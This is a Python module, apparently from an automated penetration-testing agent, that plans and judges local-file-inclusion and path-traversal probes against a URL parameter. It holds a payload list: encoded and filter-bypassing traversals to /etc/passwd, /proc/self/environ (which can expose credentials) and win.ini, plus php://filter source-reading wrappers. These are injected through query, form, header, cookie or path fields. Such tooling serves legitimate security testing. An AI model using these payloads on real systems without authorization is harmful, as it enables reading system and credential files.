"""LFI / 路径穿越验证（CP-5 · 5.2）。

只读系统只读文件做存在性验证：
- Linux：`/etc/passwd`、`/proc/self/environ`
- Windows：`C:\\Windows\\win.ini`
- PHP：`php://filter/convert.base64-encode/resource=index.php`（读源码，不执行）

判定基于响应里的**已知文件特征**（`root:x:0:0`、`[extensions]`、base64 解码后的 `<?php`），
不是"响应长度变了"这种弱信号；被 WAF/鉴权拦截记 fail，其余不确定记 uncertain。
"""
from __future__ import annotations

import base64
import re
from typing import Any, Optional
from urllib.parse import parse_qsl, quote, urlencode, urlsplit, urlunsplit

PARAM_HINTS = (
    "file", "filename", "path", "page", "include", "template", "tpl", "view",
    "doc", "document", "download", "lang", "locale", "dir", "folder", "load",
    "module", "src", "resource", "url", "target", "content",
)

SIGNATURES: dict[str, tuple[str, ...]] = {
    "linux_passwd": ("root:x:0:0", "root:*:0:0", "bin:x:1:1", "daemon:x:1:1"),
    "win_ini": ("[extensions]", "for 16-bit app support", "[fonts]", "[mci extensions]"),
    "proc_environ": ("path=/", "home=/", "pwd=/"),
    "php_source": ("<?php", "<?="),
}

BLOCKED_MARKERS = (
    "blocked", "not allowed", "illegal", "invalid path", "dangerous",
    "waf", "forbidden", "access denied", "no such file", "文件不存在", "非法",
)


def _linux_payloads() -> list[dict[str, str]]:
    return [
        {"id": "passwd-traversal", "value": "../../../../../../etc/passwd",
         "signature": "linux_passwd", "note": "相对路径穿越"},
        {"id": "passwd-encoded", "value": "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
         "signature": "linux_passwd", "note": "URL 编码穿越，绕简单过滤"},
        {"id": "passwd-double-encoded", "value": "..%252f..%252f..%252f..%252fetc%252fpasswd",
         "signature": "linux_passwd", "note": "双重编码穿越"},
        {"id": "passwd-absolute", "value": "/etc/passwd",
         "signature": "linux_passwd", "note": "绝对路径"},
        {"id": "passwd-dotdot-slash", "value": "....//....//....//....//etc/passwd",
         "signature": "linux_passwd", "note": "'....//' 变形绕过去除 ../ 的过滤器"},
        {"id": "proc-environ", "value": "/proc/self/environ",
         "signature": "proc_environ", "note": "进程环境变量（可能含凭据）"},
    ]


def _windows_payloads() -> list[dict[str, str]]:
    return [
        {"id": "winini-traversal", "value": "..\\..\\..\\..\\..\\windows\\win.ini",
         "signature": "win_ini", "note": "反斜杠穿越"},
        {"id": "winini-encoded", "value": "..%5c..%5c..%5c..%5cwindows%5cwin.ini",
         "signature": "win_ini", "note": "%5c 编码穿越"},
        {"id": "winini-absolute", "value": "C:\\Windows\\win.ini",
         "signature": "win_ini", "note": "盘符绝对路径"},
        {"id": "winini-forward", "value": "C:/Windows/win.ini",
         "signature": "win_ini", "note": "正斜杠绝对路径"},
    ]


def _php_payloads() -> list[dict[str, str]]:
    return [
        {"id": "php-filter-source",
         "value": "php://filter/convert.base64-encode/resource=index.php",
         "signature": "php_source", "note": "读取 PHP 源码（base64），不执行"},
        {"id": "php-input", "value": "php://input",
         "signature": "php_source", "note": "php://input 包装器可用性"},
    ]


def payloads(*, os_name: str = "auto", php: bool = False, limit: int = 4) -> list[dict[str, str]]:
    name = (os_name or "auto").lower()
    items: list[dict[str, str]] = []
    if name in ("linux", "auto"):
        items += _linux_payloads()
    if name in ("windows", "auto"):
        items += _windows_payloads()
    if php:
        items += _php_payloads()
    return items[: max(1, limit)]


def classify_body(body: Any) -> Optional[str]:
    """返回命中的文件特征标签；未命中返回 None。"""
    text = str(body or "")
    low = text.lower()
    for label, needles in SIGNATURES.items():
        if any(n.lower() in low for n in needles):
            return label
    # php://filter 的响应是 base64：解码后看是否是 PHP 源码
    compact = "".join(text.split())
    if compact and re.fullmatch(r"[A-Za-z0-9+/=]{16,}", compact):
        try:
            decoded = base64.b64decode(compact[:4096], validate=False)
            if b"<?php" in decoded or b"<?=" in decoded:
                return "php_source_b64"
        except Exception:  # noqa: BLE001
            pass
    return None


def judge(resp: Any) -> tuple[str, float, str]:
    if not isinstance(resp, dict):
        return "uncertain", 0.2, "无响应"
    if resp.get("error"):
        return "uncertain", 0.2, f"执行失败: {str(resp.get('error'))[:120]}"
    try:
        status = int(resp.get("status") or 0)
    except (TypeError, ValueError):
        status = 0
    body = str(resp.get("body") or resp.get("body_preview") or "")

    if status in (401, 403):
        return "fail", 0.8, f"LFI 请求被拒（{status}）"
    if status == 404:
        return "fail", 0.7, "目标文件不存在（404）"

    sig = classify_body(body)
    if sig:
        return "success", 0.95, f"响应命中只读文件特征 {sig}，确认文件读取"

    low = body.lower()
    if any(m in low for m in BLOCKED_MARKERS):
        return "fail", 0.7, "响应含拦截/过滤特征"
    if status >= 500:
        return "uncertain", 0.45, f"服务端错误 {status}"
    if status == 200:
        return "uncertain", 0.4, "200 但未命中已知文件特征（可能被过滤/重写）"
    return "uncertain", 0.35, f"状态 {status} 无法判定"


def detect_param(url: str, explicit: Optional[str] = None) -> Optional[str]:
    if explicit:
        return explicit
    try:
        params = dict(parse_qsl(urlsplit(url).query, keep_blank_values=True))
    except ValueError:
        return None
    for name in params:
        if name.lower() in PARAM_HINTS:
            return name
    return next(iter(params), None)


def set_param(url: str, param: str, value: str) -> str:
    parts = urlsplit(url)
    params = dict(parse_qsl(parts.query, keep_blank_values=True))
    params[param] = value
    return urlunsplit((parts.scheme, parts.netloc, parts.path,
                       urlencode(params, doseq=True), parts.fragment))


def _first_url(text: Any) -> Optional[str]:
    if not isinstance(text, str):
        return None
    m = re.search(r"https?://[^\s\"'<>]+", text)
    return m.group(0) if m else None


def _request_args(url: str, param: str, value: str, inject: str,
                  method: str = "GET") -> dict[str, Any]:
    mode = (inject or "query").lower()
    if mode == "form":
        return {
            "method": "POST", "url": url,
            "headers": {"Content-Type": "application/x-www-form-urlencoded"},
            "body": urlencode({param: value}), "bodyEncoding": "raw",
        }
    if mode == "header":
        return {"method": method.upper(), "url": url,
                "headers": {param: value}}
    if mode == "cookie":
        return {"method": method.upper(), "url": url,
                "cookies": {param: value}}
    if mode == "path":
        parts = urlsplit(url)
        path = parts.path.rstrip("/") + "/" + quote(value, safe="")
        return {"method": method.upper(),
                "url": urlunsplit((parts.scheme, parts.netloc, path, "", ""))}
    return {"method": method.upper(), "url": set_param(url, param, value)}


def plan(
    signal: str,
    *,
    url: Optional[str] = None,
    param: Optional[str] = None,
    os_name: str = "auto",
    php: Optional[bool] = None,
    max_branches: int = 4,
    inject: Optional[str] = None,
    method: str = "GET",
) -> dict[str, Any]:
    from app.agents.branches import new_branch

    target = url or _first_url(signal)
    if not target:
        return {"ok": False, "family": "lfi", "reason": "缺少含文件参数的 URL"}
    name = detect_param(target, param)
    if not name:
        return {"ok": False, "family": "lfi",
                "reason": "URL 中没有可注入的文件参数（file/page/path/...）"}
    php = bool(php) if php is not None else ("php" in str(signal).lower() or ".php" in target.lower())
    mode = (inject or "query").lower()
    if mode not in ("query", "form", "header", "cookie", "path"):
        mode = "query"

    branches = []
    for item in payloads(os_name=os_name, php=php, limit=max_branches):
        args = _request_args(target, name, item["value"], mode, method)
        args["label"] = f"lfi:{mode}:{item['id']}"
        branches.append(new_branch(
            "other",
            f"参数 {name} 存在 {item['id']} 路径穿越/文件包含（{mode}）",
            tool="http_request",
            args=args,
            judge={"kind": "lfi", "signature": item["signature"]},
            mechanism_pattern_id="lfi",
            notes=item["note"],
        ))
    return {"ok": True, "family": "lfi", "url": target, "param": name,
            "php": php, "inject": mode, "branches": branches}
